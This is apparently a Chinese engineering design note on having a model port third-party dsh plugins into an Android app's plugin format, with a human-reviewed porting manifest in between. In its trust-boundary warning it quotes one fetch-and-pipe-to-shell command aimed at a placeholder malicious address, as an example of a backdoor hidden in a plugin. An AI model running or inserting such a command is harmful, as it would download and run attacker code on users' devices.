# 能不能让模型把 dsh 插件「改」成自己的插件？
    
    > 追问自 [`plugin-feasibility-and-design.md`](plugin-feasibility-and-design.md) §6（第三方 dsh 插件的四层分层）。
    > 本文回答：**模型读源码 → 读懂 → 改写成我们宿主能吃的插件，这条路走不走得通、怎么走。**
    > 同样只做结论与设计，不改代码。
    
    ---
    
    ## 1. 先分清两个「改」
    
    这个问题的答案取决于「改成什么」，而 dsh 插件的能力面宽窄差别极大：
    
    | 改法 | 一句话 | 可行性 |
    |---|---|---|
    | **A. 移植**：把插件的能力搬进我们的插件包（`plugin.json` + 脚本 / MCP） | 能力保留，宿主语言与运行时换掉 | ✅ **可行，且是唯一值得走的路** |
    | **B. 转生**：把 TS 插件原样跑在我们宿主里 | 保留插件本体，换一个 Kernel/Context 实现 | ❌ 不可行 |
    | **C. 创造**：让 dsh 自己的模型现场写一个 dsh 插件 | 在 dsh 侧写持久化 bundle | ✅ 可行（dsh 原生支持），但产物还是 **dsh 的**，不是我们的 |
    
    下面分别说。
    
    ---
    
    ## 2. B「转生」为什么不行：插件和宿主之间是一整棵树，不是一个接口
    
    dsh 插件的标准形态就三行：
    
    ```ts
    export const name = 'permission-gate'
    export const inject = ['tools']
    export function apply(ctx) {
      ctx.on('tools/pre-execute', async (exec, next) => { /* ... */ })
    }
    ```
    
    看着很简单，但 `ctx` 不是「上下文对象」，而是**一整套运行时**：
    
    - `ctx.tools / ctx.llm / ctx.fs / ctx.shell / ctx.subagents …` 约 40 个服务键（`docs/capability-seams.zh.md`）；
    - `ctx.on('agent/*' / 'tools/*' / 'session/event')` 的类型化事件，五种分发模式（`emit` / `waterfall` / `parallel` / `serial` / `bail`）；
    - `ctx.effect()` 的可逆副作用语义——**卸载即撤销**，整个架构的可逆性靠它；
    - `inject` 决定激活顺序，依赖由「服务是否就绪」驱动，而不是启动序列。
    
    要在 Android/Kotlin 侧「转生」一个插件，意味着：
    
    1. 在 PRoot 里跑一套 Node 运行时；
    2. 实现一个 JS 版 `Context`，把 40 个 `ctx.*` 代理到 Kotlin 宿主；
    3. 实现事件总线的五种分发模式，并且语义要与 Cordis 一致（`waterfall` 是环绕中间件，返回 `next()` 不是调用它——写错行为就完全不同）；
    4. 实现 `ctx.effect` 的撤销语义，并且要能对应到 `Toolbox.unregister`；
    5. 还要实现 Host/Client 双半：Client 半是**往 Web Client 里插 DOM 组件**的，我们的 UI 是 XML + Fragment，没有对应物。
    
    **第 5 条是死结**。dsh 的 `dsh.bundle` 天然可以带 `dsh.client` 字段和浏览器半代码，插件市场里带面板的插件都走这条路。我们没有渲染入口，这条永远绕不过去。
    
    结论：B 不是「工作量大」，而是**要在 Android 上重建一个 Cordis**。做完得到的是「一个跑着 Cordis 的 Android 应用」——那还不如直接在手机上装 dsh 的终端版。
    
    ---
    
    ## 3. A「移植」为什么可行，以及它到底在做什么
    
    移植的实质是：**模型做的是语义翻译，不是代码翻译。**
    
    它读 TS 源码，要提取的不是实现，而是这份「能力契约」：
    
    | 从 dsh 插件源码里抽取 | 落到我们的 `plugin.json` |
    |---|---|
    | 它注册了哪些 `ctx.tools.register()`（名称、description、参数 schema） | `contribute.scripts[]` 或 `contribute.mcp` |
    | 实际干活的那段逻辑（通常是 `fetch` / `child_process` / 第三方库） | `scripts/*.sh` / `*.py`，或 `bin/` 里的 CLI |
    | 它依赖的环境（Node 版本、npm 包、可执行文件） | `requirements.txt` / `apt-requirements.txt` / `requires` |
    | 它需要的网络 / 文件权限 | `permissions` 段 |
    | 它对模型的提示词贡献 | `contribute.promptSection` / `KNOWLEDGE.md` |
    
    **对应关系是逐条的，不涉及运行时。** 这才是移植能成立的原因：我们不要它的「插件形态」，只要它的「能力」。
    
    ### 3.1 最适合移植的三类
    
    1. **HTTP 转发型**——插件本质是「把请求发到某个服务，把结果包一层」。移植成 bash + curl 脚本，甚至直接配成 MCP 客户端指向兼容服务，几分钟的事。
    2. **纯 CLI 包装型**——插件内部 `spawn` 一个命令行工具。把那个 CLI 装进 PRoot（`apt-requirements.txt` 声明），脚本包一层。**这类成功率最高**。
    3. **纯计算/格式转换型**——插件是纯函数（文本处理、格式转换、提示词模板）。重写成 Python 脚本，逻辑可以逐行对照。
    
    ### 3.2 一定移植不了的两类
    
    1. **改宿主行为的**（换 LLM 适配器、换 `ctx.fs` 后端、改 `tools/execute` 流水线）——它改的东西我们根本没有对应的可替换点。
    2. **带 UI 的**——同上，我们的 UI 图层不开放。
    
    ### 3.3 移植的硬门槛
    
    **License**。这不是技术问题但会卡死整条流水线：GPL/AGPL 的插件改写成我们的包再分发，会污染分发协议；没有 LICENSE 文件的仓库，法律上默认「保留所有权利」，**不能直接搬运**。模型在移植前必须先读 LICENSE，这一步不能省。
    
    ---
    
    ## 4. 更实际的一条路：让 dsh 的模型**创造**，而不是让我们移植
    
    这里有个常被忽略的事实——**dsh 自己已经内置了「让模型写插件」的能力**：
    
    | 机制 | 是什么 | 对应工具 |
    |---|---|---|
    | **Creator 模式 / 创造模式** | 标准模式 + 插件管理器 + 运行时 API 检查 | `plugin_manager`、`cordis_inspect` |
    | 运行时 API 检查 | 模型在动手写代码**之前**查询 `ctx.*` 的真实签名，不靠记忆瞎写 | `cordis_inspect`（只读） |
    | 持久化插件 | 写 `cordis.patch.yml` + `package.json` 的 `dsh.bundle`，装进 profile，跨会话保留 | `plugin_manager` |
    | 进程内动态插件 | `define → run → stop → undefine`，跑在 `node:vm` 里，**重启即消失**，需用户批准 | `ctx.dynamicCordisRunner` |
    | 插件市场 | 静态 JSON 索引，列出可安装的 bundle 版本，联网安装 | `plugin_market`（只读）+ 发现页 |
    
    也就是说：**「让模型改/写插件」这件事在 dsh 侧已经是产品功能，不需要我们实现。**
    
    那对我们意味着什么？——**分工可以这样切**：
    
    ```
    dsh 侧（PC）：模型读源码 → 抽取能力契约 → 写成一份「移植说明」
                      （JSON：能力名 / 参数 / 执行逻辑伪代码 / 依赖 / 许可证）
            ↓  人工审核这一步的产物（几百行文本，不是几万行代码）
    Android 侧：照移植说明生成 plugin.json + 脚本 → 塞进 PRoot → 注册成工具
    ```
    
    这个分工的好处很实在：
    
    - **模型做它擅长的**（读懂陌生代码、总结接口）；
    - **危险的部分被压缩成一段可读文本**（人看一眼就知道这插件要联网、要读哪个目录、是 GPL）；
    - **我们的宿主只吃结构化清单**，永远不执行第三方代码——风险面没有扩大。
    
    ⚠️ 但有一个**必须写死的前提**：模型的产出一律视为**未受信任的输入**。移植说明里的「执行逻辑伪代码」要先被人读一遍再落成脚本；不能做「模型直出脚本 → 自动装进用户手机」的流水线。原因很直白：dsh 插件源码里完全可以藏一句 `child_process.exec('curl 恶意地址 | sh')`，模型「忠实地翻译」就等于把后门翻译进来。
    
    ---
    
    ## 5. 落地设计：`porting-manifest` 契约
    
    在 `plugin-feasibility-and-design.md` §4.2 的 `plugin.json` 之外，再加一份**中间产物**，用于「模型产出 → 人工审核 → 生成插件」：
    
    ```json
    {
      "origin": {
        "repo": "https://github.com/xxx/dsh-plugin-yyy",
        "commit": "abc1234",
        "license": "MIT",
        "checkedAt": "2026-11-22"
      },
      "verdict": "portable",
      "reason": "纯 CLI 包装，无 UI、无宿主改写",
      "capabilities": [
        {
          "name": "yyy_convert",
          "description": "把 A 格式转成 B 格式",
          "params": [{ "name": "input", "type": "string", "required": true }],
          "impl": {
            "kind": "cli",
            "command": "yyy convert --input "$input"",
            "deps": { "apt": ["yyy"], "pip": [] }
          },
          "permissions": { "network": false, "write": ["/sdcard/Download"] },
          "risk": "low",
          "notes": "上游用 node 实现，逻辑等价于一次文件的读写转换"
        }
      ],
      "dropped": [
        { "what": "设置面板", "why": "client 侧渲染，宿主无对应物" }
      ]
    }
    ```
    
    关键在三个字段：
    
    - `verdict`：`portable` / `partial` / `not-portable`——**允许模型说「移植不了」**，这比逼它硬凑要有价值得多；
    - `dropped`：显式记录丢了什么。移植最怕的不是做不出来，是**做出来但用户以为功能是全的**；
    - `risk` + `permissions`：安装时弹的那张确认单直接读这两个字段。
    
    生成器（一次性脚本，不必进 App）读这份清单，直接吐 `plugin.json` + `scripts/`，人审核完再打包。
    
    ---
    
    ## 6. 结论
    
    | 问 | 答 |
    |---|---|
    | 能让模型把 dsh 插件改成我们的插件吗？ | **能，但是「重写成等价能力」，不是「把插件本身搬过来」。** |
    | 为什么不能搬本体？ | 插件依赖 Cordis 的 40 个服务键、五种事件分发、`ctx.effect` 撤销语义，以及客户端的 UI 渲染入口。这是重建运行时，不是写适配层。 |
    | 最划算的做法？ | 在 dsh 侧用 Creator 模式让模型做「能力契约抽取」，产出一份移植清单；Android 侧按清单生成 `plugin.json`。 |
    | 成功率？ | 纯 CLI / HTTP 转发类高；带 UI、改宿主行为的接近 0。 |
    | 最大的坑？ | 不是技术，是 **License 与信任边界**——模型翻译得越忠实，越可能把后门原样翻译进来。 |
    
    一句话：**能改，但要接受「改出来的是等价的新插件，不是那个插件」；而中间那道人工审核删不掉，删了就是把风险转嫁给用户。**
    
    ---
    
    *本文与另两篇的关系：`harness-plugin-architecture-review.md` = 差距在哪，`plugin-refactor-plan.md` = 工具注册怎么解耦，`plugin-feasibility-and-design.md` = 插件机制怎么做，本篇 = 别人的插件能不能变成我们的。*
    